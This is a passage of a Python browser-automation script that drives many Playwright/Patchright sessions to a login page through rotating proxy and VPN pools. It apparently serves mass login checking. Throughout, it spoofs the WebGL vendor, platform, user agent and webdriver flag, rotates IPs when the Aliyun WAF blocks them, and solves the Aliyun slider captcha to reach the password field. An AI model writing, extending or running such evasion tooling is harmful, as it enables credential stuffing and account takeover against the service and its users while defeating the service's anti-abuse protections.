                return False
            if hasattr(pages[0], 'is_closed') and pages[0].is_closed():
                return False
        except Exception:
            return False
        if PROXY_ENABLED and owned_bridge_ref is None:
            return False
        return True

    async def _goto_login_and_prep(p) -> None:
        _nav_ms = 25000 if _METER_PROXY is not None else 15000
        p.set_default_timeout(_nav_ms)
        with contextlib.suppress(Exception):
            p._obv_warmed = False
        goto_resp = await p.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=_nav_ms)
        # Inject overscroll CSS post-navigation so Windows Patchright skips add_init_script (which disables HTTP disk cache!).
        with contextlib.suppress(Exception):
            await p.evaluate(
                "() => { if (document.getElementById('__cb_ob_css')) return; "
                "const tgt = document.head || document.documentElement; if (!tgt) return; "
                "const s = document.createElement('style'); s.id = '__cb_ob_css'; "
                "s.textContent = 'html, body { overscroll-behavior-x: none !important; overscroll-behavior: none !important; }'; "
                "tgt.appendChild(s); }"
            )
        with contextlib.suppress(Exception):
            await p.evaluate(_DISMISS_NOTICE_JS)
        if not TRACK_BYTES and _METER_PROXY is None and goto_resp is not None:
            try:
                _cl_g = goto_resp.headers.get('content-length')
                stats['bytes_used'] += (int(_cl_g) + 450) if (_cl_g and str(_cl_g).isdigit()) else 12000
            except Exception:
                pass

    async def _attach_page(p):
        if TRACK_BYTES and _METER_PROXY is None:
            try:
                cdp_net = await ctx.new_cdp_session(p)
                p._net_cdp = cdp_net
                await cdp_net.send("Network.enable")
                _live_reqs = set()
                def _on_resp_rx(params):
                    # Only count real remote network traffic (ignore RAM route.fulfill hits where remoteIPAddress is empty)
                    if params.get('response', {}).get('remoteIPAddress'):
                        rid = params.get('requestId')
                        if rid:
                            _live_reqs.add(rid)
                def _on_load_done(params):
                    rid = params.get('requestId')
                    if rid in _live_reqs:
                        _live_reqs.discard(rid)
                        stats['bytes_used'] += params.get('encodedDataLength', 0) + 450
                def _on_load_fail(params):
                    rid = params.get('requestId')
                    if rid:
                        _live_reqs.discard(rid)
                cdp_net.on("Network.responseReceived", _on_resp_rx)
                cdp_net.on("Network.loadingFinished", _on_load_done)
                cdp_net.on("Network.loadingFailed", _on_load_fail)
            except Exception:
                pass
        if _USING_PATCHRIGHT_LINUX and hasattr(ctx, 'new_cdp_session'):
            try:
                _doc_src = (
                    "(() => { "
                    "try { Object.defineProperty(navigator, 'platform', { get: () => 'Win32' }); } catch(_) {} "
                    "try { const _patchWgl = (Cls) => { if (!Cls || !Cls.prototype) return; const _orig = Cls.prototype.getParameter; "
                    "Cls.prototype.getParameter = function(p) { if (p === 37445) return 'Google Inc. (NVIDIA)'; "
                    "if (p === 37446) return 'ANGLE (NVIDIA, NVIDIA GeForce RTX 3060 Direct3D11 vs_5_0 ps_5_0, D3D11)'; return _orig.call(this, p); }; }; "
                    "_patchWgl(window.WebGLRenderingContext); _patchWgl(window.WebGL2RenderingContext); } catch(_) {} "
                    "})()"
                )
                cdp_doc = getattr(p, '_net_cdp', None) or await ctx.new_cdp_session(p)
                if cdp_doc is not getattr(p, '_net_cdp', None):
                    p._doc_cdp = cdp_doc
                await cdp_doc.send("Page.enable")
                await cdp_doc.send("Page.addScriptToEvaluateOnNewDocument", {"source": _doc_src})
            except Exception:
                pass
        if _USING_PATCHRIGHT:
            # Keep web fonts enabled on Linux (blocking iconfont degrades Aliyun slider pass rate); opt in via UFASPROXY_CDP_BLOCK_FONTS=1
            await _apply_cdp_asset_blocks(p, ctx, block_beacons=bool(PROXY_ENABLED or vpn_coord is not None or cur_proxy_info is not None))
        if (not _USING_PATCHRIGHT) and not getattr(ctx, '_route_installed', False):
            await p.route("**/*" if _METER_PROXY is not None else _ROUTE_RE, _route_filter)
        await _goto_login_and_prep(p)

    async def open_context_and_page(max_attempts: int = 0, rotate_ip: bool = False, force_respawn: bool = False, rotate_reason: str = '') -> bool:
        """Open a new context (or hot-swap proxy in-place on living Chrome CDP) + navigate to login page."""
        nonlocal worker_epoch, ctx_vpn_epoch, ctx, owned_cdp_b, owned_bridge_ref, rot_user_info, cur_proxy_info, pool_idx, slider_cleared, ctx_counted, ctx_count, cur_browser, held_proxy_srv, _last_ctx_err
        if max_attempts <= 0:
            max_attempts = 2 if is_metered_slot else 4
        prev_pk = _proxy_key(cur_proxy_info) if cur_proxy_info else None
        if wave_limit and _checked_plus_pending() >= wave_limit:
            return False
        if rotate_ip:
            worker_epoch += 1
        _hotswap_mode = bool(rotate_ip and _can_hotswap_cdp(force_respawn=force_respawn))
        if _hotswap_mode:
            # Close sibling tabs down to p0 and release previous _PROXY_LOAD slot cleanly before rotating upstream.
            for ti in range(len(pages) - 1, 0, -1):
                await _cleanup_page(pages[ti], close_page=True)
                pages[ti] = None
            if hasattr(ctx, 'pages'):
                for _ep in list(ctx.pages):
                    if _ep is not pages[0]:
                        await _cleanup_page(_ep, close_page=True)
            slider_cleared = False
            if held_proxy_srv:
                _PROXY_LOAD[held_proxy_srv] = max(0, _PROXY_LOAD.get(held_proxy_srv, 0) - 1)
                if isinstance(held_proxy_srv, tuple):
                    _PROXY_LOAD[held_proxy_srv[0]] = max(0, _PROXY_LOAD.get(held_proxy_srv[0], 0) - 1)
                held_proxy_srv = ''
        else:
            if force_respawn and _use_cdp_def and ctx is not None and pages[0] is not None and hasattr(ctx, 'new_cdp_session'):
                with contextlib.suppress(Exception):
                    _fr_cdp = getattr(pages[0], '_net_cdp', None) or getattr(pages[0], '_doc_cdp', None)
                    _fr_cdp_owned = _fr_cdp is None
                    if _fr_cdp_owned:
                        _fr_cdp = await asyncio.wait_for(ctx.new_cdp_session(pages[0]), timeout=3.0)
                    try:
                        await asyncio.wait_for(_fr_cdp.send('Network.clearBrowserCache'), timeout=3.0)
                    finally:
                        if _fr_cdp_owned:
                            with contextlib.suppress(Exception):
                                await _fr_cdp.detach()
            await _close_ctx()
        if rotate_ip and cur_proxy_info and _is_metered_slot_url(cur_proxy_info):
            _rot_ok_init = await _call_rotate_metered_slot(cur_proxy_info, reason=rotate_reason)
            if not _rot_ok_init and not _VPNPOOL_CFG.get('api_lease_dead'):
                await asyncio.sleep(1.0)
                _rot_ok_init = await _call_rotate_metered_slot(cur_proxy_info, reason=rotate_reason)
            if _VPNPOOL_CFG.get('api_lease_dead'):
                if _hotswap_mode:
                    await _close_ctx()
                return False
            if _hotswap_mode and not _rot_ok_init:
                _hotswap_mode = False
                await _close_ctx()

        if vpn_coord is not None:
            if vpn_coord.ovpn_failed:
                return False
            if not vpn_coord.gate.is_set():
                t_vpn_lk = time.monotonic()
                try:
                    await asyncio.wait_for(vpn_coord.gate.wait(), timeout=320.0)
                except asyncio.TimeoutError:
                    return False
                _PERF.record_stall('lock', time.monotonic() - t_vpn_lk)
                if vpn_coord.ovpn_failed:
                    return False
            if NUM_CONTEXTS >= 6 and wid > 0 and (ctx_vpn_epoch != vpn_coord.epoch or stats['proxy_ctx'] < NUM_CONTEXTS):
                await asyncio.sleep(min(3.5, (wid % 16) * 0.22))

        _eff_wave_refresh = 3000 if (_METER_PROXY is not None) else WAVE_REFRESH_EVERY
        _recycle_chk = max(_eff_wave_refresh, NUM_CONTEXTS * 120)
        if (not _use_cdp_def) and browser_state is not None:
            if not browser_state['gate'].is_set():
                t_lk = time.monotonic()
                try:
                    await asyncio.wait_for(browser_state['gate'].wait(), timeout=35.0)
                except asyncio.TimeoutError:
                    return False
                _PERF.record_stall('lock', time.monotonic() - t_lk)
            elif (
                ensure_browser
                and not browser_state['recycling']
                and time.monotonic() >= browser_state.get('recycle_fail_until', 0.0)
                and (browser_state.get('force_recycle') or (stats['checked'] - browser_state.get('born_chk', 0)) >= _recycle_chk)
                and (not wave_limit or _checked_plus_pending() < wave_limit - 15)
            ):
                was_forced = bool(browser_state.get('force_recycle'))
                browser_state['recycling'] = True
                browser_state['gate'].clear()
                did_recycle = False
                try:
                    t_lk = time.monotonic()
                    try:
                        await asyncio.wait_for(browser_state['zero_evt'].wait(), timeout=(20.0 if was_forced else 8.0))
                    except asyncio.TimeoutError:
                        pass
                    _PERF.record_stall('lock', time.monotonic() - t_lk)
                    if browser_state['active'] == 0:
                        dbg("Periodic Chromium recycle (clean memory/speed reset)...")
                        new_b = await ensure_browser(force_relaunch=True)
                        cur_browser = new_b
                        did_recycle = True
                except asyncio.CancelledError:
                    raise
                except Exception:
                    pass
                finally:
                    browser_state['force_recycle'] = False if (did_recycle or not was_forced) else True
                    if did_recycle:
                        browser_state['born_ctx'] = stats['proxy_ctx']
                        browser_state['born_chk'] = stats['checked']
                        browser_state['recycle_fail_until'] = 0.0
                        _PERF.resume()
                    else:
                        browser_state['recycle_fail_until'] = time.monotonic() + 30.0
                    browser_state['recycling'] = False
                    browser_state['gate'].set()

        for attempt in range(1, max_attempts + 1):
            if wave_limit and _checked_plus_pending() >= wave_limit:
                return False
            if _VPNPOOL_CFG.get('api_lease_dead'):
                return False
            if attempt > 1:
                worker_epoch += 1
                if cur_proxy_info and _is_metered_slot_url(cur_proxy_info):
                    await _call_rotate_metered_slot(cur_proxy_info, reason=(rotate_reason or 'bad'))
                    if _VPNPOOL_CFG.get('api_lease_dead'):
                        return False
            if vpn_coord is not None:
                await vpn_coord.ensure_ovpn_alive(browser_state, stats)
                if vpn_coord.ovpn_failed:
                    return False
            rot_user_info = None
            if pool:
                picked = None
                _prune_expired_dead_proxies()
                def _is_dead(p_item) -> bool:
                    ppk = _proxy_key(p_item)
                    _ds = _VPNPOOL_CFG.get('dead_proxies') or set()
                    return (ppk[0] in _ds) or (ppk in _ds)
                def _is_rot(p_item) -> bool:
                    ppk = _proxy_key(p_item)
                    _rs = _VPNPOOL_CFG.get('rotating') or set()
                    return (ppk[0] in _rs) or (ppk in _rs)
                def _is_waitable(p_item) -> bool:
                    ppk = _proxy_key(p_item)
                    _du = _VPNPOOL_CFG.get('dead_until') or {}
                    return _is_rot(p_item) or (ppk in _du) or (ppk[0] in _du)
                _n_pool = len(pool)
                def _scan_cands():
                    u_now = _usable_gw_slot_count(pool)
                    out = []
                    for _off in range(1, _n_pool + 1):
                        _ci = (pool_idx + _off) % _n_pool
                        cand = pool[_ci]
                        pk = _proxy_key(cand)
                        if (not _is_dead(cand)) and (not _is_rot(cand)):
                            if _PROXY_FAILS.get(pk, 0) < 3 or u_now <= 1:
                                out.append((_ci, cand, pk))
                            elif not _is_metered_slot_url(cand) and not any(_is_rot(c) for c in pool):
                                _maybe_rotate_vpnpool_slot(cand, reason='bad')
                                u_now = _usable_gw_slot_count(pool)
                                if not _is_rot(cand):
                                    out.append((_ci, cand, pk))
                    return out
                def _best_cand(c_list):
                    pref = [x for x in c_list if not (prev_pk and (rotate_ip or attempt > 1) and x[2] == prev_pk)] or c_list
                    return min(pref, key=lambda x: (_PROXY_LOAD.get(x[2], 0), _PROXY_FAILS.get(x[2], 0)))
                async def _pick_with_spread(c_list):
                    if not c_list:
                        return None
                    _sel = _best_cand(c_list)
                    _init_load = _PROXY_LOAD.get(_sel[2], 0)
                    if attempt == 1 and _init_load >= 2 and any(_is_rot(c) for c in pool):
                        _spread_max = 3.5
                        _spread_end = time.monotonic() + _spread_max
                        while (
                            time.monotonic() < _spread_end
                            and any(_is_rot(c) for c in pool)
                            and not _VPNPOOL_CFG.get('api_lease_dead')
                            and not (wave_limit and _checked_plus_pending() >= wave_limit)
                        ):
                            await asyncio.sleep(0.25)
                            if _VPNPOOL_CFG.get('api_lease_dead') or (wave_limit and _checked_plus_pending() >= wave_limit):
                                return None
                            _prune_expired_dead_proxies()
                            _cands_s = _scan_cands()
                            if _cands_s:
                                _sel_s = _best_cand(_cands_s)
                                if _PROXY_LOAD.get(_sel_s[2], 0) < _init_load or not any(_is_rot(c) for c in pool):
                                    _sel = _sel_s
                                    break
                                if _is_rot(_sel[1]) or _is_dead(_sel[1]):
                                    _sel = _sel_s
                                    _init_load = _PROXY_LOAD.get(_sel[2], 0)
                        if _PROXY_LOAD.get(_sel[2], 0) >= 2 and wid > 0 and any(_is_rot(c) for c in pool):
                            await asyncio.sleep(min(0.75, (wid % 4) * 0.25))
                            if _VPNPOOL_CFG.get('api_lease_dead') or (wave_limit and _checked_plus_pending() >= wave_limit):
                                return None
                            _prune_expired_dead_proxies()
                            _cands_st = _scan_cands()
                            if _cands_st:
                                _sel = _best_cand(_cands_st)
                    elif attempt == 1 and _init_load >= 2 and _usable_gw_slot_count(pool) == 1 and _n_pool > 1:
                        _cap_end = time.monotonic() + min(1.5, 0.5 + (wid % 4) * 0.25)
                        while (
                            time.monotonic() < _cap_end
                            and _PROXY_LOAD.get(_sel[2], 0) >= 2
                            and _usable_gw_slot_count(pool) == 1
                            and not _VPNPOOL_CFG.get('api_lease_dead')
                            and not (wave_limit and _checked_plus_pending() >= wave_limit)
                        ):
                            await asyncio.sleep(0.25)
                            _prune_expired_dead_proxies()
                        if _VPNPOOL_CFG.get('api_lease_dead') or (wave_limit and _checked_plus_pending() >= wave_limit):
                            return None
                        _cands_st = _scan_cands()
                        if _cands_st:
                            _sel = _best_cand(_cands_st)
                    if _VPNPOOL_CFG.get('api_lease_dead') or (wave_limit and _checked_plus_pending() >= wave_limit):
                        return None
                    if _is_rot(_sel[1]) or _is_dead(_sel[1]):
                        _cands_after = _scan_cands()
                        if not _cands_after:
                            return None
                        _sel = _best_cand(_cands_after)
                    return _sel
                _cands = _scan_cands()
                if _cands:
                    _sel = await _pick_with_spread(_cands)
                    if _VPNPOOL_CFG.get('api_lease_dead') or (wave_limit and _checked_plus_pending() >= wave_limit):
                        return False
                    if _sel is not None:
                        pool_idx, picked = _sel[0], _sel[1]
                if picked is None:
                    _rs_now = _VPNPOOL_CFG.get('rotating') or set()
                    _ds_now = _VPNPOOL_CFG.get('dead_proxies') or set()
                    for _pk_clr in [k for k in list(_PROXY_FAILS) if k[0] not in _rs_now and k not in _rs_now and k[0] not in _ds_now and k not in _ds_now]:
                        _PROXY_FAILS.pop(_pk_clr, None)
                    if any(_is_waitable(c) for c in pool):
                        _gw_lease_alive = bool(_VPNPOOL_CFG.get('api_lease_id') and not _VPNPOOL_CFG.get('api_lease_dead'))
                        _wait_end = time.monotonic() + (70.0 if _gw_lease_alive else 45.0)
                        while (
                            time.monotonic() < _wait_end
                            and not _VPNPOOL_CFG.get('api_lease_dead')
                            and not (wave_limit and _checked_plus_pending() >= wave_limit)
                        ):
                            _prune_expired_dead_proxies()
                            if not all(_is_dead(c) or _is_rot(c) for c in pool):
                                break
                            await asyncio.sleep(0.5)
                    if _VPNPOOL_CFG.get('api_lease_dead') or (wave_limit and _checked_plus_pending() >= wave_limit):
                        return False
                    _prune_expired_dead_proxies()
                    _cands2 = []
                    for _off in range(1, _n_pool + 1):
                        _ci = (pool_idx + _off) % _n_pool
                        cand = pool[_ci]
                        pk = _proxy_key(cand)
                        if (not _is_dead(cand)) and (not _is_rot(cand)):
                            _cands2.append((_ci, cand, pk))
                    if _cands2:
                        _sel2 = await _pick_with_spread(_cands2)
                        if _VPNPOOL_CFG.get('api_lease_dead') or (wave_limit and _checked_plus_pending() >= wave_limit):
                            return False
                        if _sel2 is not None:
                            pool_idx, picked = _sel2[0], _sel2[1]
                if picked is None:
                    _alive_cands = [(i_a, c_a) for i_a, c_a in enumerate(pool) if not _is_dead(c_a) and not _is_rot(c_a)]
                    if _VPNPOOL_CFG.get('api_lease_dead') or not _alive_cands:
                        _last_ctx_err = 'lease_dead' if _VPNPOOL_CFG.get('api_lease_dead') else 'all_proxies_rotating_or_dead'
                        if attempt < max_attempts and not _VPNPOOL_CFG.get('api_lease_dead') and any(_is_waitable(c_a) for c_a in pool):
                            await asyncio.sleep(1.5)
                            continue
                        return False
                    pool_idx, picked = _alive_cands[0]
                cur_proxy_info = picked
                held_proxy_srv = _proxy_key(cur_proxy_info) if cur_proxy_info else ''
                if held_proxy_srv:
                    _PROXY_LOAD[held_proxy_srv] = _PROXY_LOAD.get(held_proxy_srv, 0) + 1
                    _PROXY_LOAD[held_proxy_srv[0]] = _PROXY_LOAD.get(held_proxy_srv[0], 0) + 1
            b = None
            try:
                if browser_state is not None and not browser_state['gate'].is_set():
                    try:
                        await asyncio.wait_for(browser_state['gate'].wait(), timeout=45.0)
                    except asyncio.TimeoutError:
                        await _close_ctx()
                        continue
                if browser_state is not None and not ctx_counted:
                    ctx_counted = True
                    browser_state['active'] += 1
                    browser_state['zero_evt'].clear()

                ctx_opts = {}
                if cur_proxy_info and cur_proxy_info.get('username'):
                    rot_user_info = await rotated_user_async(
                        cur_proxy_info['username'],
                        cur_proxy_info.get('server', ''),
                        session_id=f"{_RUN_SALT}w{wid}v{wave_idx}e{worker_epoch}a{attempt}"
                    )
                    proxy_conf = {
                        'server':   cur_proxy_info['server'],
                        'username': rot_user_info['user'],
                        'password': cur_proxy_info.get('password', ''),
                    }
                    if not _TUI_ACTIVE: p_out(f"  [{now()[11:]}] w{wid} context proxy: {safe_proxy_str(proxy_conf)}...")
                    ctx_opts['proxy'] = proxy_conf
                elif cur_proxy_info:
                    px_copy = {k: v for k, v in cur_proxy_info.items() if v is not None}
                    ctx_opts['proxy'] = px_copy
                if PROXY_ENABLED:
                    px_chk = ctx_opts.get('proxy') or {}
                    if not px_chk.get('server'):
                        raise RuntimeError("PROXY_ENABLED=True but context proxy missing — aborting to protect IP")

                t_ctx0 = time.monotonic()
                _did_hotswap = False
                if _hotswap_mode and _can_hotswap_cdp():
                    _hs_ok = True
                    # Clear origin storage/cookies via CDP BEFORE leaving origin for about:blank; preserve HTTP cache unless force_respawn.
                    if hasattr(ctx, 'new_cdp_session'):
                        with contextlib.suppress(Exception):
                            _hs_cdp = getattr(pages[0], '_net_cdp', None) or getattr(pages[0], '_doc_cdp', None)
                            _hs_cdp_owned = _hs_cdp is None
                            if _hs_cdp_owned:
                                _hs_cdp = await asyncio.wait_for(ctx.new_cdp_session(pages[0]), timeout=3.0)
                            try:
                                _origin = '/'.join(LOGIN_PAGE.split('/', 3)[:3])
                                await asyncio.wait_for(_hs_cdp.send('Storage.clearDataForOrigin', {'origin': _origin, 'storageTypes': 'all'}), timeout=3.0)
                                await asyncio.wait_for(_hs_cdp.send('Network.clearBrowserCookies'), timeout=3.0)
                                if force_respawn:
                                    await asyncio.wait_for(_hs_cdp.send('Network.clearBrowserCache'), timeout=3.0)
                            finally:
                                if _hs_cdp_owned:
                                    with contextlib.suppress(Exception):
                                        await _hs_cdp.detach()
                    if hasattr(ctx, 'clear_cookies'):
                        with contextlib.suppress(Exception):
                            await asyncio.wait_for(ctx.clear_cookies(), timeout=5.0)
                    if PROXY_ENABLED:
                        _pb_obj, _pb_port, _pb_slot = owned_bridge_ref
                        _px_conf_hs = ctx_opts['proxy']
                        with contextlib.suppress(Exception):
                            await asyncio.wait_for(pages[0].goto('about:blank', wait_until='commit', timeout=2000), timeout=2.5)
                        if _pb_slot:
                            if _is_metered_slot_url(_px_conf_hs):
                                _hs_ok = False
                            else:
                                _hs_ok = bool(_pb_obj.update_slot(_pb_slot, _build_raw_proxy_url(_px_conf_hs)))
                        else:
                            _su_hs = _px_conf_hs.get('username') or ''
                            _same_m_slot = (prev_pk is None) or (_su_hs == prev_pk[1])
                            if (not _is_metered_slot_url(_px_conf_hs)) or _pb_obj is not _METER_PROXY or _su_hs not in _pb_obj._slots or not _same_m_slot:
                                _hs_ok = False
                    if _hs_ok:
                        await _goto_login_and_prep(pages[0])
                        ctx_vpn_epoch = vpn_coord.epoch if vpn_coord else 0
                        stats['proxy_ctx'] += 1
                        ctx_count += 1
                        _did_hotswap = True
                    else:
                        _hotswap_mode = False
                        _saved_px = cur_proxy_info
                        _saved_rot = rot_user_info
                        await _close_ctx()
                        cur_proxy_info = _saved_px
                        rot_user_info = _saved_rot
                        held_proxy_srv = _proxy_key(cur_proxy_info) if cur_proxy_info else ''
                        if held_proxy_srv:
                            _PROXY_LOAD[held_proxy_srv] = _PROXY_LOAD.get(held_proxy_srv, 0) + 1
                            _PROXY_LOAD[held_proxy_srv[0]] = _PROXY_LOAD.get(held_proxy_srv[0], 0) + 1
                        if browser_state is not None and not ctx_counted:
                            ctx_counted = True
                            browser_state['active'] += 1
                            browser_state['zero_evt'].clear()
                if _did_hotswap:
                    _ctx_dt = time.monotonic() - t_ctx0
                    if _ctx_dt >= 4.0:
                        _PERF.record_stall('proxy', _ctx_dt)
                    return True
                if _use_cdp_def:
                    px_srv_arg = ''
                    if PROXY_ENABLED:
                        px_srv_arg, owned_bridge_ref = await _open_cdp_proxy_bridge(ctx_opts['proxy'])
                    _launch_kw = {'headless': HEADLESS, 'humanize': True, 'proxy_server': px_srv_arg}
                    if worker_cache_dir and 'disk_cache_dir' in inspect.signature(launch_browser_smart).parameters:
                        await _run_daemon_blocking(_seed_worker_cache_dir, worker_cache_dir, timeout_s=4.0)
                        _launch_kw['disk_cache_dir'] = worker_cache_dir
                    cdp_b = await launch_browser_smart(**_launch_kw)
                    t_ctx0 = time.monotonic()
                    owned_cdp_b = cdp_b
                    ctx_count = 1
                    b = cur_browser = cdp_b
                    if browser_state is not None:
                        browser_state['force_recycle'] = False
                        browser_state['born_ctx'] = stats['proxy_ctx']
                        browser_state['born_chk'] = stats['checked']
                    if not cdp_b.contexts:
                        raise RuntimeError("Chrome CDP default context unavailable")
                    ctx = cdp_b.contexts[0]
                else:
                    b = await ensure_browser() if ensure_browser else cur_browser
                    try:
                        if hasattr(b, 'is_connected') and not b.is_connected() and ensure_browser:
                            b = await ensure_browser(force_relaunch=True, stale_browser=b)
                    except Exception:
                        if ensure_browser:
                            b = await ensure_browser(force_relaunch=True, stale_browser=b)
                    cur_browser = b
                    if not _USING_PATCHRIGHT:
                        ctx_opts['has_touch'] = bool(_PLAT['is_android'] or _PLAT['is_termux_native'])
                        ctx_opts['service_workers'] = 'block'
                    if _USING_PATCHRIGHT_LINUX:
                        _cmaj = _detect_chrome_major(_find_google_chrome() or 'google-chrome')
                        ctx_opts['user_agent'] = f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{_cmaj}.0.0.0 Safari/537.36"
                        ctx_opts['locale'] = 'en-US'
                    if PROXY_ENABLED and ctx_opts.get('proxy') and _is_cdp_non_incognito_browser(b):
                        if owned_bridge_ref is not None:
                            try:
                                _pb_obj, _pb_port, _pb_slot = owned_bridge_ref
                                _pb_obj.close_zero_auth_port(_pb_port, remove_slot_user=_pb_slot)
                            except Exception:
                                pass
                            owned_bridge_ref = None
                        px_srv_ctx, owned_bridge_ref = await _open_cdp_proxy_bridge(ctx_opts['proxy'])
                        ctx_opts['proxy'] = {'server': px_srv_ctx}
                    _ctx_task = asyncio.create_task(b.new_context(**ctx_opts))
                    try:
                        ctx = await asyncio.wait_for(_ctx_task, timeout=12.0)
                    except asyncio.TimeoutError:
                        def _cleanup_leaked_ctx(fut):
                            try:
                                leaked = fut.result()
                                if leaked is not None:
                                    _track_bg_task(leaked.close())
                            except BaseException:
                                pass
                        if _ctx_task.done():
                            _cleanup_leaked_ctx(_ctx_task)
                        else:
                            _ctx_task.add_done_callback(_cleanup_leaked_ctx)
                        raise
                    # Patchright+Chrome Aliyun Captcha fails (F001/F008) whenever route() intercepts network;
                    # _LocalMeteringProxy handles host allowlist and TCP byte metering at the socket layer.
                    if (not _USING_PATCHRIGHT) and hasattr(ctx, 'route'):
                        await ctx.route("**/*", _route_filter)
                        try:
                            ctx._route_installed = True
                        except Exception:
                            pass
                if not _USING_PATCHRIGHT:
                    stealth_js = (
                        "try { Object.defineProperty(navigator, 'webdriver', { get: () => undefined }); } catch(_) {}"
                        if _USING_STEALTH_PATCH else ""
                    )
                    if stealth_js:
                        await ctx.add_init_script(f"(() => {{ {stealth_js} }})()")
                stats['proxy_ctx'] += 1
                ctx_vpn_epoch = vpn_coord.epoch if vpn_coord else 0
                if owned_cdp_b is not None and ctx.pages:
                    pages[0] = ctx.pages[0]
                else:
                    pages[0] = await asyncio.wait_for(ctx.new_page(), timeout=10.0)
                await _attach_page(pages[0])
                _ctx_dt = time.monotonic() - t_ctx0
                if _ctx_dt >= 4.0:
                    _PERF.record_stall('proxy', _ctx_dt)
                    if cur_proxy_info and _ctx_dt >= 12.0:
                        pk = _proxy_key(cur_proxy_info)
                        _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 1
                        if _PROXY_FAILS[pk] >= 5 and not _is_metered_slot_url(cur_proxy_info) and _usable_gw_slot_count(pool) > 1:
                            _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='bad')
                return True
            except Exception as e:
                _last_ctx_err = f"{type(e).__name__}:{str(e)[:28]}"
                err_s = str(e)
                err_low = err_s.lower()
                is_browser_dead = ('err_' not in err_low and 'net::' not in err_low) and any(
                    k in err_low for k in ('browser has been closed', 'browser closed', 'connection closed', 'target page, context or browser has been closed')
                )
                if is_browser_dead and b is not None:
                    try:
                        if hasattr(b, 'is_connected') and b.is_connected():
                            is_browser_dead = False
                    except Exception:
                        pass
                if ensure_browser and is_browser_dead:
                    await _close_ctx()
                    if browser_state is not None:
                        browser_state['gate'].clear()
                    try:
                        if browser_state is not None:
                            try:
                                await asyncio.wait_for(browser_state['zero_evt'].wait(), timeout=5.0)
                            except asyncio.TimeoutError:
                                pass
                        cur_browser = await ensure_browser(force_relaunch=True, stale_browser=b)
                    except asyncio.CancelledError:
                        raise
                    except Exception:
                        pass
                    finally:
                        if browser_state is not None:
                            browser_state['gate'].set()
                elif cur_proxy_info:
                    pk = _proxy_key(cur_proxy_info)
                    _PROXY_FAILS[pk] = _PROXY_FAILS.get(pk, 0) + 1
                    if _PROXY_FAILS[pk] >= 4 and not _is_metered_slot_url(cur_proxy_info) and (_usable_gw_slot_count(pool) > 1 or not any(_is_rot(c) or _is_dead(c) for c in pool)):
                        _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='bad')
                if ('ERR_TUNNEL_CONNECTION_FAILED' in err_s or 'ERR_PROXY_CONNECTION_FAILED' in err_s) and rot_user_info:
                    bad_reg = rot_user_info.get('region', '').lower()
                    if bad_reg and bad_reg not in ('proxy', 'direct'):
                        async with _get_rotation_lock():
                            _TUNNEL_BLACKLIST.add(bad_reg)
                        dbg(f"w{wid} region [{bad_reg.upper()}] blacklisted")
                dbg(f"w{wid} open_ctx attempt {attempt}/{max_attempts}: {err_s[:70]}")
                await _close_ctx()
                if attempt == max_attempts:
                    if not _TUI_ACTIVE: p_out(f"{c(RED)}[!] w{wid} exhausted {max_attempts} proxy attempts{W}")
                    return False
                await asyncio.sleep(random.uniform(0.3, 0.8))
        return False

    async def ensure_slider_cleared(target_page=None) -> bool:
        """Ensure Aliyun slider is solved once per context, then open Tab 2/3 pipelining."""
        nonlocal slider_cleared, _last_ctx_err
        if slider_cleared and target_page is None:
            return True
        p0 = target_page if target_page is not None else pages[0]
        if p0 is None:
            _last_ctx_err = 'p0_none'
            return False
        _mlk = _get_browser_mouse_lock(cur_browser)
        try:
            await p0.wait_for_selector('input[type="password"], #aliyunCaptcha-sliding-slider, .btn_slide, #waf_nc_block, #block_message, #renderData', timeout=8000)
        except Exception:
            pass
        has_pwd = False
        try:
            has_pwd = await p0.evaluate("""() => {
                const inp = document.querySelector('input[type="password"]');
                if (!inp) return false;
                const cs = getComputedStyle(inp);
                const sl = document.querySelector('#aliyunCaptcha-sliding-slider, .btn_slide, #waf_nc_block, #WAF_NC_WRAPPER');
                const slVis = sl && sl.getBoundingClientRect().width > 0 && getComputedStyle(sl).display !== 'none' && getComputedStyle(sl).visibility !== 'hidden';
                return inp.getBoundingClientRect().width > 0 && cs.display !== 'none' && cs.visibility !== 'hidden' && !slVis;
            }""")
        except Exception:
            has_pwd = False
        if not has_pwd:
            if await _page_has_block_dom(p0):
                stats['waf'] += 1
                stats['waf_blocked'] += 1
                _PERF.on_outcome('WAF_BLK', 0.0)
                _PERF.record_stall('waf_blk', 2.0)
                _last_ctx_err = 'waf_ip_blocked'
                if cur_proxy_info:
                    pk_init = _proxy_key(cur_proxy_info)
                    _PROXY_FAILS[pk_init] = _PROXY_FAILS.get(pk_init, 0) + 5
                    if not _is_metered_slot_url(cur_proxy_info) and _can_rotate_waf_blocked(pool, fails=_PROXY_FAILS[pk_init]):
                        _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf_blocked')
                return False
        if not has_pwd:
            _use_lk, _use_bf = _needs_browser_drag_lock(shared_browser, n_tabs, cdp_per_worker=_use_cdp_def)
            _eff_dlk = (_get_win_fill_lock() if (_PLAT.get('is_win') and _use_bf) else _mlk) if _use_lk else None
            with contextlib.suppress(Exception):
                p0._waf_f011 = False
                p0._waf_f001 = False
            if not await solve_waf(p0, ctx, drag_lock=_eff_dlk, bring_front=_use_bf):
                if getattr(p0, '_waf_f011', False):
                    stats['waf'] += 1
                    _PERF.on_outcome('WAF', 0.0)
                    _last_ctx_err = 'waf_f011'
                    if cur_proxy_info:
                        pk_init = _proxy_key(cur_proxy_info)
                        _PROXY_FAILS[pk_init] = _PROXY_FAILS.get(pk_init, 0) + 5
                        if not _is_metered_slot_url(cur_proxy_info) and _usable_gw_slot_count(pool) > 1:
                            _maybe_rotate_vpnpool_slot(cur_proxy_info, reason='waf_f011')
                elif getattr(p0, '_waf_f001', False):
                    _last_ctx_err = 'waf_f001'
                else:
                    _last_ctx_err = 'solve_waf_false'
                return False
            try:
                await p0.wait_for_selector('input[type="password"]', timeout=4000)
            except Exception:
                _last_ctx_err = 'pwd_wait_timeout'
                return False

        try:
            has_slider = await p0.evaluate("""() => {
                const v = el => !!(el && el.getBoundingClientRect().width > 0 && getComputedStyle(el).display !== 'none' && getComputedStyle(el).visibility !== 'hidden');
                const s = document.getElementById('aliyunCaptcha-sliding-slider') || document.querySelector('.btn_slide') || document.querySelector('[id*="sliding-slider"]');
